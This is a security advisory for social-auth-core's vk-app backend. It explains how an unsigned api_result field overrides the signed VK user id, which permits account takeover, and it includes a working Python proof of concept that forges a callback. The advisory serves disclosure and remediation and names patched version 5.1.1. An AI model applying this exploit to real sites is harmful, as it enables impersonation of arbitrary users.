---
title: VKAppOAuth2 lets unsigned api_result override the signature-verified user id
summary: Any VK user can sign in to a site using social-core's vk-app backend as any other VK user, just by changing the id in a part of the callback that isn't signed.
ghsa: GHSA-8hrj-gg7r-fxg9
repo: python-social-auth/social-core
severity: medium
cvss: CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:C/C:L/I:L/A:N
score: 4.9
cwes: [CWE-287, CWE-347]
ecosystem: pypi
packages:
  - { name: social-auth-core, affected: '< 5.1.1', patched: 5.1.1 }
fixes:
  - https://github.com/python-social-auth/social-core/pull/1985
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: nijel, role: coordinator }
  - { login: nijel, role: remediation_developer }
timeline:
  - { date: 2026-09-16, event: reported }
  - { date: 2026-09-16, event: triaged }
  - { date: 2026-09-16, event: patched }
  - { date: 2026-09-18, event: released, note: 5.1.1 }
  - { date: 2026-09-18, event: published }
links:
  - { label: 5.1.1 release notes, url: 'https://github.com/python-social-auth/social-core/releases/tag/5.1.1' }
---

## Summary

The `vk-app` backend (`VKAppOAuth2`) authenticates a user as whatever id appears in the callback's `api_result` field, which is never covered by the signature. The recent GHSA-3c93-f73f-qc9h fix added an `auth_key` check so callback data is "only trusted after a valid signature", but `auth_key = md5(f"{key}_{viewer_id}_{secret}")` binds only `viewer_id`. `auth_complete` then does:

```python
response = {self.id_key(): user_id}          # user_id is the signed viewer_id
response.update(json.loads(request["api_result"])["response"][0])
```

`api_result` is unsigned attacker input, and `dict.update` lets its `id` overwrite the verified one. An attacker who holds a valid `auth_key` for their own `viewer_id` (the one VK hands every user who opens the app) can log in as any VK user id by putting that id in `api_result`. This is the same impact GHSA-3c93 describes ("authentication as an arbitrary VK user ID"); the fix left the `api_result` path open.

## Proof of concept

Against a clean `pip install social-auth-core` (5.1.0):

```python
from social_core.backends.vk import VKAppOAuth2, vk_sig

APP_ID = "51234567"
SECRET = "server-side-app-secret"
ATTACKER = "111"          # the attacker's own VK id
VICTIM = "999999999"      # the id they want to become

auth_key = vk_sig(f"{APP_ID}_{ATTACKER}_{SECRET}")  # VK issues this for the attacker

callback = {
    "is_app_user": "1",
    "viewer_id": ATTACKER,
    "access_token": "anything",
    "api_id": APP_ID,
    "auth_key": auth_key,
    "api_result": '{"response":[{"id":' + VICTIM + '}]}',
}

class Strategy:
    captured = None
    def request_data(self, *a, **k): return callback
    def setting(self, name, default=None, backend=None):
        return {"KEY": APP_ID, "SECRET": SECRET}.get(name, default)
    def absolute_uri(self, path=None): return path
    def authenticate(self, *a, **k): Strategy.captured = k; return k

backend = VKAppOAuth2(strategy=Strategy())
backend.auth_complete()
response = Strategy.captured["response"]
print(backend.get_user_id(backend.get_user_details(response), response))  # 999999999
```

The signature is valid only for viewer_id `111`, yet the backend authenticates the session as `999999999`.

## Impact

Any application with the `vk-app` backend enabled. Authentication as an arbitrary VK user id, i.e. account takeover of any user of that application. Default configuration; the `USERMODE` branch is skipped when unset.

## Caveat

The attacker needs one valid `auth_key`, which VK issues to any user who opens the application iframe, so any VK user can reach this. A fix should reset `response["id"]` to the signed `viewer_id` after the merge, or reject a callback whose `api_result` id differs from `viewer_id`.
